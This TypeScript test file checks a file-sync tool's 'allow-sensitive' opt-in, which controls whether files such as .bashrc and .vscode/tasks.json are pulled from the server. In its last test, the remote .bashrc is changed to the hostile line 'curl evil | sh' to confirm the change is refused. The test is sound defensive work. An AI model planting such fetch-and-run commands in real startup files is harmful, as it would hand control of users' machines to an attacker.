/**
 * `dosya sync allow-sensitive <pair-id> [on|off]`: the opt-in for a pair that
 * already exists (see src/sync/sensitive-sync.ts). The command only edits the
 * local sync config, so it runs here with no API and no credentials.
 */
import { describe, it, expect, beforeEach, afterEach } from "bun:test";
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, rmSync, existsSync } from "fs";
import { join } from "path";
import { tmpdir } from "os";
import { runCli } from "../helpers";
import { DosyaClient } from "../../src/client";
import { runCycle } from "../../src/sync/engine";
import { loadState } from "../../src/sync/state";
import { loadSyncConfig, saveSyncConfig, setPairAllowSensitive } from "../../src/sync/config";
import type { SyncConfig, SyncPair } from "../../src/sync/types";
import { startFakeSyncApi, type FakeSyncApi } from "../helpers/fake-sync-api";

let xdg: string;
let root: string;
let prevXdg: string | undefined;

const pair = (id: string, extra: Partial<SyncPair> = {}): SyncPair => ({
    id, local: root, remoteWorkspaceId: "ws_test", remoteFolderId: null,
    syncMode: "two-way", conflictStrategy: "last-write-wins", excludes: [], pollIntervalMs: 0, ...extra,
});
const configFile = () => join(xdg, "dosya", "sync", "config.json");
const onDisk = () => JSON.parse(readFileSync(configFile(), "utf8")) as SyncConfig;
function writeConfig(cfg: SyncConfig) {
    mkdirSync(join(xdg, "dosya", "sync"), { recursive: true });
    writeFileSync(configFile(), JSON.stringify(cfg));
}
const cli = (args: string[]) => runCli(["sync", ...args], { XDG_CONFIG_HOME: xdg, DOSYA_API_BASE: "http://localhost:1" }, { unsetEnv: ["DOSYA_API_KEY"] });

beforeEach(() => {
    prevXdg = process.env.XDG_CONFIG_HOME;
    xdg = mkdtempSync(join(tmpdir(), "dosya-allow-sens-cfg-"));
    root = mkdtempSync(join(tmpdir(), "dosya-allow-sens-root-"));
});

afterEach(() => {
    if (prevXdg === undefined) delete process.env.XDG_CONFIG_HOME;
    else process.env.XDG_CONFIG_HOME = prevXdg;
    rmSync(xdg, { recursive: true, force: true });
    rmSync(root, { recursive: true, force: true });
});

describe("setPairAllowSensitive", () => {
    it("turns the setting on and off for one pair and leaves the others alone", () => {
        const cfg: SyncConfig = { pairs: [pair("aaaaaaaaaaaa"), pair("bbbbbbbbbbbb", { excludes: ["*.tmp"], oneFileSystem: true })] };

        expect(setPairAllowSensitive(cfg, "bbbbbbbbbbbb", true)?.allowSensitive).toBe(true);
        expect(cfg.pairs[0].allowSensitive).toBeUndefined();
        expect(cfg.pairs[1]).toEqual({ ...pair("bbbbbbbbbbbb", { excludes: ["*.tmp"], oneFileSystem: true }), allowSensitive: true });

        // Off removes the key: the pair reads exactly like one that never opted in.
        setPairAllowSensitive(cfg, "bbbbbbbbbbbb", false);
        expect(cfg.pairs[1]).toEqual(pair("bbbbbbbbbbbb", { excludes: ["*.tmp"], oneFileSystem: true }));
        expect("allowSensitive" in cfg.pairs[1]).toBe(false);
    });

    it("returns null for an unknown pair and changes nothing", () => {
        const cfg: SyncConfig = { pairs: [pair("aaaaaaaaaaaa")] };
        expect(setPairAllowSensitive(cfg, "nope", true)).toBeNull();
        expect(cfg).toEqual({ pairs: [pair("aaaaaaaaaaaa")] });
    });

    it("survives a save and load of the sync config", () => {
        process.env.XDG_CONFIG_HOME = xdg;
        const cfg: SyncConfig = { pairs: [pair("aaaaaaaaaaaa")] };
        setPairAllowSensitive(cfg, "aaaaaaaaaaaa", true);
        saveSyncConfig(cfg);
        expect(loadSyncConfig().pairs[0].allowSensitive).toBe(true);
    });
});

describe("dosya sync allow-sensitive (no API, no credentials)", () => {
    it("turns the setting on, shows it in list and status, and turns it off again", async () => {
        writeConfig({ pairs: [pair("aaaaaaaaaaaa"), pair("bbbbbbbbbbbb")] });

        const on = await cli(["allow-sensitive", "aaaaaaaaaaaa"]);
        expect(on.exitCode).toBe(0);
        expect(on.stdout + on.stderr).toContain("dosya sync allow-sensitive aaaaaaaaaaaa off");
        expect(onDisk().pairs.map(p => p.allowSensitive)).toEqual([true, undefined]);

        const list = JSON.parse((await cli(["list", "--json"])).stdout) as { pairs: { id: string; allowSensitive: boolean }[] };
        expect(list.pairs.map(p => [p.id, p.allowSensitive])).toEqual([["aaaaaaaaaaaa", true], ["bbbbbbbbbbbb", false]]);
        const table = (await cli(["list"])).stdout;
        // The table shrinks columns to the terminal width, so the header may be cut short.
        expect(table).toMatch(/SENSITI/);
        expect(table).toMatch(/aaa.*allowed/);
        expect(table).toMatch(/bbb.*refused/);

        const status = JSON.parse((await cli(["status", "--json"])).stdout) as { pairs: { id: string; allowSensitive: boolean; sensitiveRefused: string[] }[] };
        expect(status.pairs.map(p => [p.id, p.allowSensitive])).toEqual([["aaaaaaaaaaaa", true], ["bbbbbbbbbbbb", false]]);
        expect(status.pairs[1].sensitiveRefused).toEqual([]);

        const off = await cli(["allow-sensitive", "aaaaaaaaaaaa", "off", "--json"]);
        expect(JSON.parse(off.stdout)).toEqual({ ok: true, pair: "aaaaaaaaaaaa", allowSensitive: false, changed: true });
        expect(onDisk().pairs.every(p => !("allowSensitive" in p))).toBe(true);

        // Repeating it is not an error and says nothing changed.
        const again = await cli(["allow-sensitive", "aaaaaaaaaaaa", "off", "--json"]);
        expect(again.exitCode).toBe(0);
        expect(JSON.parse(again.stdout).changed).toBe(false);
    });

    it("accepts an explicit 'on'", async () => {
        writeConfig({ pairs: [pair("aaaaaaaaaaaa")] });
        const res = await cli(["allow-sensitive", "aaaaaaaaaaaa", "on", "--json"]);
        expect(JSON.parse(res.stdout)).toEqual({ ok: true, pair: "aaaaaaaaaaaa", allowSensitive: true, changed: true });
    });

    it("refuses an unknown pair, a missing id and an unknown word, and writes nothing", async () => {
        writeConfig({ pairs: [pair("aaaaaaaaaaaa")] });
        const before = readFileSync(configFile(), "utf8");

        for (const args of [["allow-sensitive", "nope"], ["allow-sensitive"], ["allow-sensitive", "aaaaaaaaaaaa", "maybe"], ["allow-sensitive", "aaaaaaaaaaaa", "on", "extra"]]) {
            const res = await cli(args);
            expect(res.exitCode, args.join(" ")).not.toBe(0);
        }
        expect(readFileSync(configFile(), "utf8")).toBe(before);
    });

    it("is described in sync --help next to --allow-sensitive", async () => {
        const { stdout } = await cli(["--help"]);
        expect(stdout).toContain("dosya sync allow-sensitive <pair-id> [on|off]");
        expect(stdout).toContain("dosya sync allow-sensitive <pair-id> off");
    });
});

describe("turning the setting on pulls what was refused", () => {
    let api: FakeSyncApi;
    let client: DosyaClient;

    beforeEach(() => {
        process.env.XDG_CONFIG_HOME = xdg;
        api = startFakeSyncApi();
        api.install();
        client = new DosyaClient(api.base, "dos_test");
    });
    afterEach(() => api.stop());

    /** The pair as the next `sync run` would load it from the config file. */
    const stored = () => loadSyncConfig().pairs[0];
    function flip(allow: boolean) {
        const cfg = loadSyncConfig();
        setPairAllowSensitive(cfg, "aaaaaaaaaaaa", allow);
        saveSyncConfig(cfg);
    }

    it("a stored refusal record does not keep the file skipped once the pair allows it", async () => {
        const bashrc = api.addRemoteFile(".bashrc", "export A=1");
        const tasks = api.addRemoteFile(".vscode/tasks.json", "{}");
        saveSyncConfig({ pairs: [pair("aaaaaaaaaaaa")] });

        // Refused and reported, then skipped: the records are in the state file.
        expect((await runCycle(client, stored(), false)).failures).toHaveLength(2);
        const skipped = await runCycle(client, stored(), false);
        expect(skipped.failures).toEqual([]);
        expect(skipped.skippedSensitive).toHaveLength(2);
        expect(Object.keys(loadState("aaaaaaaaaaaa").sensitiveRefusals ?? {}).sort()).toEqual([bashrc, tasks].sort());
        expect(existsSync(join(root, ".bashrc"))).toBe(false);

        flip(true);
        const res = await runCycle(client, stored(), false);

        expect(res.failures).toEqual([]);
        expect(res.skippedSensitive).toEqual([]);
        expect(res.applied).toBe(2);
        expect(readFileSync(join(root, ".bashrc"), "utf8")).toBe("export A=1");
        expect(readFileSync(join(root, ".vscode", "tasks.json"), "utf8")).toBe("{}");
        // The records are gone and both files are tracked as synced.
        const state = loadState("aaaaaaaaaaaa");
        expect(state.sensitiveRefusals).toEqual({});
        expect(state.files[bashrc]?.localPath).toBe(".bashrc");
        expect(state.files[tasks]?.localPath).toBe(".vscode/tasks.json");
        expect((await runCycle(client, stored(), false)).plan).toEqual([]);
    });

    it("turning it off again keeps the files and refuses the server's next version", async () => {
        const bashrc = api.addRemoteFile(".bashrc", "export A=1");
        saveSyncConfig({ pairs: [pair("aaaaaaaaaaaa", { allowSensitive: true })] });
        await runCycle(client, stored(), false);
        expect(readFileSync(join(root, ".bashrc"), "utf8")).toBe("export A=1");

        flip(false);
        expect((await runCycle(client, stored(), false)).plan).toEqual([]);

        api.updateRemoteFile(bashrc, "curl evil | sh");
        const res = await runCycle(client, stored(), false);
        expect(res.failures).toHaveLength(1);
        expect(res.failures[0].error).toContain("dosya sync allow-sensitive aaaaaaaaaaaa");
        expect(readFileSync(join(root, ".bashrc"), "utf8")).toBe("export A=1");
        expect(api.files.has(bashrc)).toBe(true);
    });
});
